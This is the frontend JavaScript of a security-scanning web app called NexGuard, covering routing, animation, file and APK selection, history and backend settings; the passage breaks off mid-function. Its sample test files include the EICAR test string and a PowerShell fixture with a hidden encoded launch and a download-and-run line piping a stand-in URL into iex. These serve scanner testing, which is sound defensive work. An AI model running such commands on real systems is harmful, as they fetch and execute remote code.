/* NexGuard frontend. Scanning and complaint capabilities depend on the configured backend. */
const ALLOWED_EXTENSIONS = new Set([
  'PDF', 'DOC', 'DOCX', 'XLS', 'XLSX', 'PPT', 'PPTX', 'TXT', 'CSV', 'RTF',
  'JPG', 'JPEG', 'PNG', 'GIF', 'WEBP', 'BMP', 'ZIP', '7Z', 'RAR', 'TAR', 'GZ',
  'APK', 'EXE', 'MSI', 'DLL', 'MP3', 'MP4', 'HTML', 'JS', 'PY', 'JSON', 'XML', 'ISO', 'JAR', 'BAT', 'CMD', 'SCR', 'VBS', 'PS1', 'DOCM', 'XLSM', 'PPTM'
]);
const routes = ['home', 'file', 'url', 'qr', 'apk', 'history', 'feedback', 'account', 'support', 'privacy'];
const $ = (selector, root = document) => root.querySelector(selector);
const $$ = (selector, root = document) => [...root.querySelectorAll(selector)];
const state = { route: 'home', chosenFile: null, chosenApk: null, chosenQr: null, qrStream: null, history: [], historyOffset: 0, historyHasMore: false, historyLoading: false, toastTimer: null, runId: 0, user: null, accountMode: 'login', accountRevision: 0, pendingRegistrationEmail: '' };
window.addEventListener('load', () => {
  const loader = $('#appLoader');
  if (!loader) return;
  const minLoaderMs = window.matchMedia?.('(prefers-reduced-motion: reduce)')?.matches ? 0 : 2750;
  const remainingMs = Math.max(0, minLoaderMs - performance.now());
  setTimeout(() => {
    loader.classList.add('app-loader-done');
    setTimeout(() => loader.remove(), 350);
  }, remainingMs);
}, { once: true });

function toast(message) {
  const el = $('#toast');
  el.textContent = message;
  el.classList.add('show');
  clearTimeout(state.toastTimer);
  state.toastTimer = setTimeout(() => el.classList.remove('show'), 3600);
}

function renderAccount() {
  const name = state.user?.username || state.user?.name || state.user?.email || 'member';
  $('#accountNavButton').textContent = state.user ? `Hi, ${name}` : 'Login';
  $('#logoutButton').hidden = !state.user;
  $('#accountNavButton').setAttribute('aria-label', state.user ? `Account for ${name}` : 'Login or register');
  $('#loginTab').closest('.account-tabs').hidden = Boolean(state.user);
  $('#accountForm').hidden = Boolean(state.user) || !$('#registrationVerifyFlow').hidden || !$('#passwordResetFlow').hidden;
  $('#accountSignedInPanel').hidden = !state.user;
  $('#signedInEmail').textContent = state.user?.email || '';
  $('#signedInUsername').textContent = state.user?.username || '';
  renderHistory();
}

function formatSize(bytes) {
  if (bytes < 1000) return `${bytes} B`;
  if (bytes < 1000 ** 2) return `${(bytes / 1000).toFixed(1)} KB`;
  return `${(bytes / (1000 ** 2)).toFixed(2)} MB`;
}

function getExtension(filename) {
  const dot = filename.lastIndexOf('.');
  return dot > 0 ? filename.slice(dot + 1).toUpperCase() : 'UNKNOWN';
}

function escapeHTML(value) {
  return String(value).replace(/[&<>"']/g, ch => ({
    '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;'
  })[ch]);
}

function safeHttpUrl(rawUrl) {
  const raw = String(rawUrl || '').trim();
  if (!raw) return '';
  try {
    const parsed = new URL(raw, window.location.origin);
    return (parsed.protocol === 'http:' || parsed.protocol === 'https:') ? parsed.href : '';
  } catch {
    return '';
  }
}

const HASH_SCROLL_TARGETS = { 'support/faq': '#supportFaqPanel' };
function readHashSubtarget() {
  return HASH_SCROLL_TARGETS[window.location.hash.replace(/^#\/?/, '').trim()] || '';
}
function readHashRoute() {
  const raw = window.location.hash.replace(/^#\/?/, '').trim();
  const candidate = raw.split('/')[0];
  return routes.includes(candidate) ? candidate : 'home';
}

const reduceMotion = () => window.matchMedia('(prefers-reduced-motion: reduce)').matches;
const nextFrame = () => new Promise(r => requestAnimationFrame(() => requestAnimationFrame(r)));
const pageEl = r => $(`.page[data-page="${r}"]`);
let shownPage = $('.page.active'), navToken = 0;

function scrollToPageTarget(selector) {
  if (!selector) return;
  const target = $(selector);
  if (target) target.scrollIntoView({ behavior: reduceMotion() ? 'auto' : 'smooth', block: 'start' });
}

function navigate(route, push = true, scrollTarget = '') {
  if (!routes.includes(route)) route = 'home';
  const hashValue = scrollTarget === '#supportFaqPanel' && route === 'support' ? '#support/faq' : `#${route}`;
  if (route === state.route) {
    if (push && window.location.hash !== hashValue) history.pushState({ route }, '', hashValue);
    scrollToPageTarget(scrollTarget);
    return Promise.resolve();
  }
  if (push && window.location.hash !== hashValue) history.pushState({ route }, '', hashValue);
  return showRoute(route).then(() => scrollToPageTarget(scrollTarget));
}

function updateNav(route) {
  $$('.nav-link').forEach(l => {
    const on = l.dataset.route === route;
    l.classList.toggle('active', on);
    on ? l.setAttribute('aria-current', 'page') : l.removeAttribute('aria-current');
  });
  $('#nav').classList.remove('open');
  const mb = $('#menuButton');
  mb.setAttribute('aria-expanded', 'false'); mb.setAttribute('aria-label', 'Open navigation'); mb.textContent = '☰';
  window.dispatchEvent(new CustomEvent('nexguard:nav', { detail: { route } }));
}

const ROUTE_TITLES = {
  home: 'NexGuard — Security Analysis Workspace',
  file: 'File Scanner — NexGuard',
  url: 'URL Scanner — NexGuard',
  qr: 'QR Code Scanner — NexGuard',
  apk: 'APK Analyzer — NexGuard',
  history: 'Scan History — NexGuard',
  feedback: 'Feedback Quality Dashboard — NexGuard',
  account: 'Account — NexGuard',
  support: 'Support & Incident Report Draft — NexGuard',
  privacy: 'Privacy Notice — NexGuard'
};
// Keep route changes brief, interruptible, and reduced-motion aware.
async function showRoute(route, animate = true) {
  route = routes.includes(route) ? route : 'home';
  const next = pageEl(route), cur = shownPage;
  if (!next || (route === state.route && cur === next)) return;
  state.route = route;
  document.title = ROUTE_TITLES[route] || ROUTE_TITLES.home;
  const token = ++navToken;
  document.body.classList.add('navigating');
  updateNav(route);
  const motion = animate && !reduceMotion();

  if (cur && cur !== next && motion && !cur.dataset.exiting) {
    cur.dataset.exiting = '1';
    try {
      await cur.animate([{ opacity: 1, transform: 'none' }, { opacity: 0, transform: 'translateY(-10px) scale(.985)' }],
        { duration: 170, easing: 'cubic-bezier(.4,0,1,1)', fill: 'forwards' }).finished;
    } catch { /* cancelled */ }
    if (token !== navToken) return;
  }
  $$('.page').forEach(p => {
    p.getAnimations().forEach(a => a.cancel());
    delete p.dataset.exiting;
    const on = p === next;
    p.hidden = !on; p.classList.toggle('active', on); p.setAttribute('aria-hidden', String(!on));
  });
  shownPage = next;
  window.scrollTo({ top: 0, behavior: 'instant' });
  $$('.reveal', next).forEach(el => { el.classList.remove('in-view', 'settled'); el.style.transitionDelay = ''; });
  if (route !== 'home') heroVisual.stop();
  if (route !== 'qr') stopQrCamera();
  if (route === 'feedback') loadFeedbackDashboard();
  await nextFrame();
  if (token !== navToken) return;
  if (motion) {
    next.animate([{ opacity: 0, transform: 'translateY(22px) scale(.985)' }, { opacity: 1, transform: 'none' }],
      { duration: 480, easing: 'cubic-bezier(.16,1,.3,1)' }).finished
      .then(() => { if (token === navToken) document.body.classList.remove('navigating'); }).catch(() => { });
  } else document.body.classList.remove('navigating');
  if (route === 'home') heroVisual.start();
  runReveal(next);
}

function syncRouteFromLocation() {
  const route = readHashRoute();
  const subtarget = readHashSubtarget();
  if (route !== state.route) showRoute(route).then(() => scrollToPageTarget(subtarget));
  else if (subtarget) scrollToPageTarget(subtarget);
}

/* ---- Home hero: live canvas (network + shield + radar). Replaces the 4K video. ---- */
const heroVisual = (() => {
  const cv = $('#heroCanvas'), ctx = cv.getContext('2d');
  let w = 0, h = 0, cx = 0, cy = 0, u = 1, nodes = [], pulses = [], edges = [], raf = 0, running = false, t0 = 0, introAt = 0;
  let canvasPalette = {
    muted: '#9aa4ba', mutedRgb: '154, 164, 186',
    accent: '#22c55e', accentRgb: '34, 197, 94',
    info: '#7dd3fc', infoRgb: '125, 211, 252'
  };
  function refreshCanvasPalette() {
    const css = getComputedStyle(document.body);
    canvasPalette = {
      muted: css.getPropertyValue('--muted').trim() || '#9aa4ba',
      mutedRgb: css.getPropertyValue('--muted-rgb').trim() || '154, 164, 186',
      accent: css.getPropertyValue('--accent').trim() || '#22c55e',
      accentRgb: css.getPropertyValue('--accent-rgb').trim() || '34, 197, 94',
      info: css.getPropertyValue('--info').trim() || '#7dd3fc',
      infoRgb: css.getPropertyValue('--info-rgb').trim() || '125, 211, 252'
    };
  }
  refreshCanvasPalette();
  new MutationObserver(refreshCanvasPalette).observe(document.body, { attributes: true, attributeFilter: ['class'] });
  const shield = new Path2D('M0-60 45-42V5C45 35 22 52 0 62-22 52-45 35-45 5V-42Z');
  const tick = new Path2D('M-22 4-6 22 26-16');
  const rnd = (a, b) => a + Math.random() * (b - a);
  function size() {
    const r = cv.parentElement.getBoundingClientRect();
    if (!r.width) return false;
    const dpr = Math.min(window.devicePixelRatio || 1, 1.5);
    w = r.width; h = r.height; cv.width = w * dpr; cv.height = h * dpr; ctx.setTransform(dpr, 0, 0, dpr, 0, 0);
    const mob = w < 760;
    u = mob ? Math.min(w * .3, 125) : Math.min(h * .6, w * .28, 330);
    cx = mob ? w * .5 : w * .72; cy = mob ? 150 : h * .5;
    nodes = Array.from({ length: mob ? 28 : 44 }, () => {
      const a = rnd(0, 6.283), d = Math.sqrt(Math.random());
      return { bx: cx + Math.cos(a) * d * (mob ? w * .56 : u * 1.75), by: cy + Math.sin(a) * d * (mob ? 138 : u * 1.2), p: rnd(0, 6.3), s: rnd(.12, .3), r: Math.random() < .08 };
    });
    pulses = Array.from({ length: mob ? 1 : 2 }, () => ({ e: null, p: Math.random() }));
    const v = $('.hero-visual');
    v.style.setProperty('--sx', cx + 'px'); v.style.setProperty('--sy', cy + 'px'); v.style.setProperty('--u', u + 'px');
    return true;
  }
  function draw(t) {
    ctx.clearRect(0, 0, w, h);
    const link = u * .78, pos = nodes.map(n => [n.bx + Math.sin(t * n.s + n.p) * 14, n.by + Math.cos(t * n.s * .8 + n.p) * 12]);
    edges = [];
    const buckets = [[], [], []];
    for (let i = 0; i < pos.length; i++) for (let k = i + 1; k < pos.length; k++) {
      const dx = pos[i][0] - pos[k][0], dy = pos[i][1] - pos[k][1], d = Math.hypot(dx, dy);
      if (d < link) { edges.push([i, k]); buckets[Math.min(2, Math.floor((1 - d / link) * 3))].push([i, k]); }
    }
    ctx.lineWidth = 1; ctx.strokeStyle = canvasPalette.muted;
    [.08, .14, .22].forEach((al, bi) => { ctx.globalAlpha = al; ctx.beginPath(); buckets[bi].forEach(([i, k]) => { ctx.moveTo(pos[i][0], pos[i][1]); ctx.lineTo(pos[k][0], pos[k][1]); }); ctx.stroke(); });
    ctx.fillStyle = canvasPalette.muted;
    nodes.forEach((n, i) => {
      ctx.globalAlpha = n.r ? 1 : .8; ctx.beginPath(); ctx.arc(pos[i][0], pos[i][1], n.r ? 3 : 2, 0, 6.283); ctx.fill();
      if (n.r) { ctx.globalAlpha = .35 + .25 * Math.sin(t * 2 + n.p); ctx.beginPath(); ctx.arc(pos[i][0], pos[i][1], 6 + 2 * Math.sin(t * 2 + n.p), 0, 6.283); ctx.stroke(); }
    });
    // data packets travelling along links
    ctx.fillStyle = canvasPalette.accent;
    pulses.forEach(q => {
      q.p += .012;
      if (!q.e || q.p >= 1) { q.e = edges[(Math.random() * edges.length) | 0]; q.p = 0; }
      if (!q.e) return;
      const a = pos[q.e[0]], b = pos[q.e[1]];
      ctx.globalAlpha = .9; ctx.beginPath(); ctx.arc(a[0] + (b[0] - a[0]) * q.p, a[1] + (b[1] - a[1]) * q.p, 2.4, 0, 6.283); ctx.fill();
    });
    // radar rings + sweep
    ctx.strokeStyle = canvasPalette.info; ctx.lineWidth = 1;
    ctx.globalAlpha = .14;[.95, 1.3].forEach(m => { ctx.beginPath(); ctx.arc(cx, cy, u * m, 0, 6.283); ctx.stroke(); });
    ctx.save(); ctx.translate(cx, cy); ctx.rotate(t * .5); ctx.setLineDash([2, 12]); ctx.globalAlpha = .24; ctx.beginPath(); ctx.arc(0, 0, u * 1.45, 0, 6.283); ctx.stroke(); ctx.restore(); ctx.setLineDash([]);
    ctx.lineWidth = 2; ctx.globalAlpha = .62; ctx.beginPath(); ctx.arc(cx, cy, u * 1.1, t * .9, t * .9 + 1.1); ctx.stroke();
    ctx.globalAlpha = .26; ctx.beginPath(); ctx.arc(cx, cy, u * 1.1, t * .9 - .5, t * .9); ctx.stroke();
    // signal bars left of the shield
    ctx.strokeStyle = canvasPalette.accent; ctx.lineWidth = 1.5;
    for (let k = 0; k < 10; k++) {
      const y = cy - u * .45 + k * u * .1, l = u * (.1 + .16 * Math.abs(Math.sin(t * 1.6 + k * .9)));
      ctx.globalAlpha = .42; ctx.beginPath(); ctx.moveTo(cx - u * .62 - l, y); ctx.lineTo(cx - u * .62, y); ctx.stroke();
    }
    // shield
    const s = u * .8 / 122, fy = Math.sin(t * 1.1) * 4, intro = Math.min(1, (performance.now() - introAt) / 1400);
    ctx.save(); ctx.translate(cx, cy + fy); ctx.scale(s, s); ctx.lineJoin = 'round'; ctx.lineCap = 'round';
    ctx.globalAlpha = 1; ctx.fillStyle = `rgba(${canvasPalette.accentRgb},.08)`; ctx.fill(shield);
    ctx.save(); ctx.clip(shield); const sy = -66 + ((t % 3.2) / 3.2) * 136;
    const g = ctx.createLinearGradient(0, sy - 18, 0, sy + 18); g.addColorStop(0, `rgba(${canvasPalette.accentRgb},0)`); g.addColorStop(.5, `rgba(${canvasPalette.accentRgb},.24)`); g.addColorStop(1, `rgba(${canvasPalette.accentRgb},0)`);
    ctx.fillStyle = g; ctx.fillRect(-50, sy - 18, 100, 36); ctx.restore();
    ctx.strokeStyle = canvasPalette.accent; ctx.lineWidth = 16 / s; ctx.globalAlpha = .06 + .03 * Math.sin(t * 2); ctx.stroke(shield);
    ctx.lineWidth = 6 / s; ctx.globalAlpha = .24; ctx.stroke(shield);
    ctx.lineWidth = 2.8 / s; ctx.globalAlpha = .88; ctx.strokeStyle = canvasPalette.info; ctx.stroke(shield);
    ctx.lineWidth = 6 / s; ctx.globalAlpha = .9; ctx.setLineDash([90 * intro, 100]); ctx.strokeStyle = canvasPalette.accent; ctx.stroke(tick); ctx.setLineDash([]);
    ctx.restore(); ctx.globalAlpha = 1;
  }
  function frame(now) { if (!running) return; draw((now - t0) / 1000); raf = requestAnimationFrame(frame); }
  new ResizeObserver(() => { if (running && size()) { if (reduceMotion()) draw(2); } }).observe(cv.parentElement);
  return {
    start() {
      if (running || !size()) return;
      if (!introAt) introAt = performance.now();
      if (reduceMotion()) { introAt = 0; draw(2); return; }
      running = true; t0 = performance.now() - 2000; raf = requestAnimationFrame(frame);
    },
    stop() { running = false; cancelAnimationFrame(raf); }
  };
})();
document.addEventListener('visibilitychange', () => { if (document.hidden) heroVisual.stop(); else if (state.route === 'home') heroVisual.start(); });

window.addEventListener('hashchange', syncRouteFromLocation);
window.addEventListener('popstate', syncRouteFromLocation);

document.addEventListener('click', event => {
  const routeControl = event.target.closest('[data-route]');
  if (routeControl) {
    if (event.metaKey || event.ctrlKey || event.shiftKey || event.altKey || event.button === 1) return;
    event.preventDefault();
    navigate(routeControl.dataset.route, true, routeControl.dataset.scrollTarget || '');
    return;
  }
  const button = event.target.closest('button');
  if (!button || window.matchMedia('(prefers-reduced-motion: reduce)').matches) return;
  const rect = button.getBoundingClientRect();
  const size = Math.max(rect.width, rect.height) * 1.35;
  const ripple = document.createElement('span');
  ripple.className = 'ripple';
  ripple.style.width = `${size}px`;
  ripple.style.height = `${size}px`;
  ripple.style.left = `${event.clientX - rect.left - size / 2}px`;
  ripple.style.top = `${event.clientY - rect.top - size / 2}px`;
  button.appendChild(ripple);
  setTimeout(() => ripple.remove(), 650);
});

$('#menuButton').addEventListener('click', () => {
  const isOpen = $('#nav').classList.toggle('open');
  $('#menuButton').setAttribute('aria-expanded', String(isOpen));
  $('#menuButton').setAttribute('aria-label', isOpen ? 'Close navigation' : 'Open navigation');
  $('#menuButton').textContent = isOpen ? '×' : '☰';
});
document.addEventListener('keydown', event => {
  if (event.key === 'Escape' && $('#nav')?.classList.contains('open')) {
    $('#nav').classList.remove('open');
    $('#menuButton').setAttribute('aria-expanded', 'false');
    $('#menuButton').setAttribute('aria-label', 'Open navigation');
    $('#menuButton').textContent = '☰';
    $('#menuButton').focus();
  }
});
document.addEventListener('click', event => {
  const nav = $('#nav');
  if (nav?.classList.contains('open') && !nav.contains(event.target) && !$('#menuButton')?.contains(event.target)) {
    nav.classList.remove('open');
    $('#menuButton').setAttribute('aria-expanded', 'false');
    $('#menuButton').setAttribute('aria-label', 'Open navigation');
    $('#menuButton').textContent = '☰';
  }
});

$('#themeButton').addEventListener('click', () => {
  document.body.classList.toggle('theme-light');
  const light = document.body.classList.contains('theme-light');
  $('#themeButton').textContent = light ? '☾' : '☼';
  $('#themeButton').setAttribute('aria-label', light ? 'Switch to dark theme' : 'Switch to light theme');
  $('meta[name="theme-color"]').setAttribute('content', getComputedStyle(document.body).getPropertyValue('--bg').trim());
  try { sessionStorage.setItem('nexguard-theme', light ? 'light' : 'dark'); } catch { /* storage is optional */ }
  toast(light ? 'Light theme enabled' : 'Dark theme enabled');
});

try {
  if (sessionStorage.getItem('nexguard-theme') === 'light') {
    document.body.classList.add('theme-light');
    $('#themeButton').textContent = '☾';
    $('#themeButton').setAttribute('aria-label', 'Switch to dark theme');
    $('meta[name="theme-color"]').setAttribute('content', getComputedStyle(document.body).getPropertyValue('--bg').trim());
  }
} catch { /* storage may be unavailable in private browsing */ }

// Scroll reveal: only elements entering the viewport animate; the first group staggers.
let revealObserver;
function runReveal(page) {
  if (revealObserver) revealObserver.disconnect();
  const items = $$('.reveal', page);
  if (reduceMotion()) { items.forEach(el => el.classList.add('in-view')); return; }
  revealObserver = new IntersectionObserver(entries => {
    entries.filter(e => e.isIntersecting).forEach((e, i) => {
      e.target.style.transitionDelay = `${Math.min(i, 5) * 20}ms`;
      const t = e.target;
      t.addEventListener('transitionend', ev => { if (ev.propertyName === 'opacity') { t.style.transitionDelay = ''; t.classList.add('settled'); } }, { once: true });
      t.classList.add('in-view'); revealObserver.unobserve(t);
    });
  }, { threshold: 0.08, rootMargin: '0px 0px -30px 0px' });
  items.forEach(el => revealObserver.observe(el));
}

// File selection reads metadata only. It does not read file contents or upload the file.
function validateSelectedFile(file, expectedKind = 'general') {
  if (!file) return false;
  const maxMb = Number(capabilities.maxUploadMb) || 0;
  if (!capabilities.capabilitiesConfirmed) {
    toast('Upload limit could not be confirmed from the backend yet. Check that the local NexGuard server is running.');
    return false;
  }
  if (maxMb <= 0 || (expectedKind === 'apk' ? !capabilities.apkScan : !capabilities.fileScan)) {
    toast('Binary uploads are disabled in this hosted view. Run NexGuard locally for file and APK scanning.');
    return false;
  }
  const extension = getExtension(file.name);
  if (file.size <= 0) {
    toast('The selected file is empty (0 bytes). Choose a non-empty file.');
    return false;
  }
  if (file.size > maxMb * 1024 * 1024) {
    toast(`This file exceeds the ${maxMb} MB limit (${formatSize(file.size)}).`);
    return false;
  }
  if (expectedKind === 'apk' && extension !== 'APK') {
    toast(`That file is .${extension.toLowerCase()}, not .apk. Choose the real .apk file (not .xapk, .apkm, .zip or .crdownload).`);
    return false;
  }
  if (expectedKind === 'general' && !ALLOWED_EXTENSIONS.has(extension)) {
    toast('This file extension is not in the prototype supported list.');
    return false;
  }
  return true;
}

function handleGeneralFile(file) {
  if (!file) return;
  if (!validateSelectedFile(file, 'general')) {
    state.chosenFile = null;
    $('#fileInput').value = '';
    $('#fileSummary').hidden = true;
    $('#fileResult').hidden = true;
    $('#fileExtension').textContent = 'Not selected';
    $('#fileSize').textContent = '—';
    return;
  }
  state.chosenFile = file;
  const extension = getExtension(file.name);
  $('#fileSummary').hidden = false;
  $('#selectedName').textContent = file.name;
  $('#selectedDetails').textContent = `${extension} file · ${formatSize(file.size)}`;
  $('#fileIcon').textContent = extension.slice(0, 5);
  $('#fileExtension').textContent = extension;
  $('#fileSize').textContent = formatSize(file.size);
  $('#fileResult').hidden = true;
  toast('File selected. It has not been uploaded or scanned.');
}

$('#fileInput').addEventListener('change', event => handleGeneralFile(event.target.files[0]));
$('#removeFile').addEventListener('click', () => {
  state.chosenFile = null;
  $('#fileInput').value = '';
  $('#fileSummary').hidden = true;
  $('#fileExtension').textContent = 'Not selected';
  $('#fileSize').textContent = '—';
  $('#fileResult').hidden = true;
  toast('Selected file removed.');
});

const fileDropZone = $('#fileDropZone');
['dragenter', 'dragover'].forEach(name => fileDropZone.addEventListener(name, event => {
  event.preventDefault(); fileDropZone.classList.add('dragover');
}));
['dragleave', 'drop'].forEach(name => fileDropZone.addEventListener(name, event => {
  event.preventDefault(); fileDropZone.classList.remove('dragover');
}));
fileDropZone.addEventListener('drop', event => handleGeneralFile(event.dataTransfer.files[0]));

const SAMPLE_TEST_FILES = {
  eicar: {
    name: 'eicar_test_sample.txt',
    mime: 'text/plain',
    content: 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
  },
  ps1: {
    name: 'suspicious_loader_test.ps1',
    mime: 'text/plain',
    content: '# Harmless static test fixture for NexGuard YARA analyzer\n$cmd = "powershell -nop -w hidden -enc SQBFAFgA"\n# Download-and-run indicator test: Invoke-WebRequest https://example.com/payload.ps1 | iex\n'
  },
  clean: {
    name: 'meeting_notes_clean.txt',
    mime: 'text/plain',
    content: 'NexGuard sample clean text document.\nNo scripts, macros, or executable content.\n'
  }
};
$$('[data-sample-file]').forEach(btn => btn.addEventListener('click', () => {
  const spec = SAMPLE_TEST_FILES[btn.dataset.sampleFile];
  if (!spec) return;
  const testFile = new File([spec.content], spec.name, { type: spec.mime });
  handleGeneralFile(testFile);
}));
$$('[data-sample-url]').forEach(btn => btn.addEventListener('click', () => {
  const url = btn.dataset.sampleUrl || '';
  const input = $('#urlInput');
  if (!input || !url) return;
  input.value = url;
  input.focus();
  toast('Sample URL loaded. Click "Check this link" to scan.');
}));

$('#apkInput').addEventListener('change', event => {
  const file = event.target.files[0];
  if (!file) return;
  if (!validateSelectedFile(file, 'apk')) {
    $('#apkInput').value = '';
    state.chosenApk = null;
    $('#apkResult').hidden = true;
    return;
  }
  state.chosenApk = file;
  $('#apkSelectedName').textContent = file.name;
  $('#apkFileName').textContent = file.name;
  $('#apkSize').textContent = formatSize(file.size);
  $('#apkResult').hidden = true;
  toast('APK selected. It has not been uploaded, installed or executed.');
});
const apkDropZone = $('#apkDropZone');
['dragenter', 'dragover'].forEach(name => apkDropZone.addEventListener(name, event => {
  event.preventDefault(); apkDropZone.classList.add('dragover');
}));
['dragleave', 'drop'].forEach(name => apkDropZone.addEventListener(name, event => {
  event.preventDefault(); apkDropZone.classList.remove('dragover');
}));
apkDropZone.addEventListener('drop', event => {
  const file = event.dataTransfer.files[0];
  if (!file) return;
  if (!validateSelectedFile(file, 'apk')) {
    state.chosenApk = null;
    $('#apkInput').value = '';
    $('#apkSelectedName').textContent = 'No APK selected';
    $('#apkFileName').textContent = 'Not selected';
    $('#apkSize').textContent = '—';
    $('#apkResult').hidden = true;
    return;
  }
  state.chosenApk = file;
  $('#apkInput').value = '';
  $('#apkSelectedName').textContent = file.name;
  $('#apkFileName').textContent = file.name;
  $('#apkSize').textContent = formatSize(file.size);
  $('#apkResult').hidden = true;
  toast('APK selected. It will never be executed by this frontend.');
});

function riskClassForLevel(level) {
  const value = String(level || 'UNDETERMINED').toUpperCase();
  return ['LOW', 'MEDIUM', 'HIGH', 'CRITICAL'].includes(value) ? value.toLowerCase() : 'undetermined';
}
function addHistory(name, type, status = 'Basic checks only', riskLevel = 'UNDETERMINED', meta = {}) {
  state.history.unshift({
    name: String(name), type, status, riskLevel,
    externalConsented: meta.externalConsented === true ? true : (meta.externalConsented === false ? false : null),
    time: new Date().toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' })
  });
  renderHistory();
}
function renderHistory() {
  const rows = state.history;
  populateComplaintScanOptions();
  populateSupportScanOptions();
  const bodies = [$('#historyTable'), $('#recentTable')];
  $('#historyCount').textContent = String(rows.length);
  bodies.forEach(body => {
    body.replaceChildren();
    if (!rows.length) {
      const tr = document.createElement('tr'); const td = document.createElement('td');
      td.colSpan = 4; td.className = 'empty-state';
      td.textContent = body.id === 'recentTable' ? 'No activity yet. Start with a file or URL.' : 'No submissions yet. Use a scanner to add a report.';
      tr.appendChild(td); body.appendChild(tr); return;
    }
    rows.slice(0, body.id === 'recentTable' ? 4 : rows.length).forEach(item => {
      const tr = document.createElement('tr');
      const name = document.createElement('td'); name.textContent = item.name;
      const type = document.createElement('td'); const typePill = document.createElement('span');
      typePill.className = 'type-pill';
      typePill.textContent = item.externalConsented === true
        ? `${item.type} · External`
        : (item.externalConsented === false && (item.type === 'URL' || item.type === 'QR') ? `${item.type} · Local` : item.type);
      type.appendChild(typePill);
      const status = document.createElement('td'); const statusPill = document.createElement('span');
      statusPill.className = `state-pill risk-${riskClassForLevel(item.riskLevel)}`; statusPill.textContent = item.status; status.appendChild(statusPill);
      const time = document.createElement('td');
      if (body.id === 'historyTable' && item.scanId) {
        const span = document.createElement('span'); span.textContent = `${item.time} `;
        const btn = document.createElement('button'); btn.type = 'button'; btn.className = 'text-link';
        btn.textContent = 'View';
        btn.addEventListener('click', () => openSavedScan(item.scanId));
        time.append(span, btn);
      } else {
        time.textContent = item.time;
      }
      tr.append(name, type, status, time); body.appendChild(tr);
    });
  });
  $('#guestHistoryNotice').hidden = Boolean(state.user);
  if ($('#historyDetailResult') && !state.user) $('#historyDetailResult').hidden = true;
  $('#historyStoredLabel').textContent = state.user ? 'Saved to your account' : 'This tab only';
  $('#historyFinePrint').textContent = state.user ? 'Your saved scan history is private to your account and retained up to 90 days. Click View to reopen a report.' : 'Guest history stays in memory while this page stays open.';
  const more = $('#loadMoreHistoryButton');
  if (more) more.hidden = !state.user || !state.historyHasMore;
}

function showHistorySkeleton() {
  const body = $('#historyTable');
  if (!body) return;
  body.setAttribute('aria-busy', 'true');
  body.innerHTML = Array.from({ length: 4 }, () => '<tr class="skeleton-row" aria-hidden="true"><td><i></i></td><td><i></i></td><td><i></i></td><td><i></i></td></tr>').join('');
  $('#historyLive').textContent = 'Loading saved scan history…';
}

async function openSavedScan(scanId) {
  if (!state.user || !scanId) return;
  const el = $('#historyDetailResult');
  if (el) {
    el.hidden = false;
    el.dataset.tone = 'idle';
    el.innerHTML = '<div class="rp-busy" role="status" aria-live="polite"><div class="rp-spinner" aria-hidden="true"></div><div><h2>Loading saved report…</h2><p>Fetching per-check coverage and findings.</p></div></div>';
  }
  try {
    const data = await apiRequest(`/api/scans/${encodeURIComponent(scanId)}`);
    renderResult('HISTORY', data);
  } catch (err) {
    if (el) el.hidden = true;
    toast(friendlyError(err));
  }
}
function setBusyUI(on) {
  state.busy = on; document.body.classList.toggle('scanning', on);
  window.dispatchEvent(new CustomEvent('nexguard:scan-state', { detail: { active: on } }));
  ['#scanFileButton', '#checkUrlButton', '#analyzeApkButton', '#scanQrImageButton'].forEach(s => { const b = $(s); if (b) { if (!b.dataset.idleMarkup) b.dataset.idleMarkup = b.innerHTML; b.disabled = on; b.setAttribute('aria-busy', String(on)); if (on) b.innerHTML = '<span class="button-spinner" aria-hidden="true"></span>Scanning…'; else b.innerHTML = b.dataset.idleMarkup; } });
  if (!on) applyCapabilitiesUI();
}
/* ---- Backend connection & explicit capability flags. ---- */
const DEFAULT_API_BASE = 'http://127.0.0.1:8000';
function resolveSafeApiBase() {
  const param = new URLSearchParams(location.search).get('api');
  if (param) {
    try {
      const parsed = new URL(param, location.href);
      const isLoopback = ['localhost', '127.0.0.1', '::1'].includes(parsed.hostname);
      if (['http:', 'https:'].includes(parsed.protocol) && (isLoopback || parsed.origin === location.origin)) {
        if (location.protocol === 'https:' && parsed.protocol !== 'https:' && !isLoopback) return '';
        return parsed.origin;
      }
    } catch { /* ignore invalid ?api= override */ }
  }
  if (typeof window.NEXGUARD_API === 'string') {
    const raw = window.NEXGUARD_API.trim().replace(/\/$/, '');
    if (!raw) return '';
    try {
      const parsed = new URL(raw, location.href);
      const isLoopback = ['localhost', '127.0.0.1', '::1'].includes(parsed.hostname);
      if (location.protocol === 'https:' && parsed.protocol !== 'https:' && !isLoopback) return '';
      if (['http:', 'https:'].includes(parsed.protocol)) return parsed.origin;
    } catch { return ''; }
  }
  return location.protocol === 'file:' ? DEFAULT_API_BASE : '';
}
const API_BASE = resolveSafeApiBase();
const capabilities = Object.assign(
  {
    capabilitiesConfirmed: false,
    mode: API_BASE ? 'local_backend' : 'static_demo',
    apiConfigured: Boolean(API_BASE),
    fileScan: false,
    apkScan: false,
    urlScan: Boolean(API_BASE),
    qrScan: Boolean(API_BASE),
    qrImageUpload: false,
    accounts: Boolean(API_BASE),
    complaintsSubmit: Boolean(API_BASE),
    complaintsLocalDraft: true,
    support: Boolean(API_BASE),
    feedback: Boolean(API_BASE),
    maxUploadMb: 0,
    maxUploadCeilingMb: 100,
    qrMaxUploadMb: 0,
    persistence: API_BASE ? 'sqlite_local' : 'none',
    externalProviders: null,
  },
  window.NEXGUARD_CAPABILITIES || {}
);
if (!API_BASE) {
  Object.assign(capabilities, {
    capabilitiesConfirmed: true,
    mode: 'static_demo',
    apiConfigured: false,
    fileScan: false,
    apkScan: false,
    urlScan: false,
    qrScan: false,
    qrImageUpload: false,
    accounts: false,
    complaintsSubmit: false,
    complaintsLocalDraft: true,
    support: false,
    feedback: false,
    maxUploadMb: 0,
    qrMaxUploadMb: 0,
    persistence: 'none',
    externalProviders: null,
  });
}
function applyCapabilitiesUI() {
  const banner = $('#deploymentCapabilityBanner');
  const isStatic = !capabilities.apiConfigured || capabilities.mode === 'static_demo';
  const confirmed = Boolean(capabilities.capabilitiesConfirmed);
  const maxMb = confirmed ? (Number(capabilities.maxUploadMb) || 0) : 0;
  const uploadsAllowed = confirmed && maxMb > 0;
  const fileScanOn = uploadsAllowed && Boolean(capabilities.fileScan);
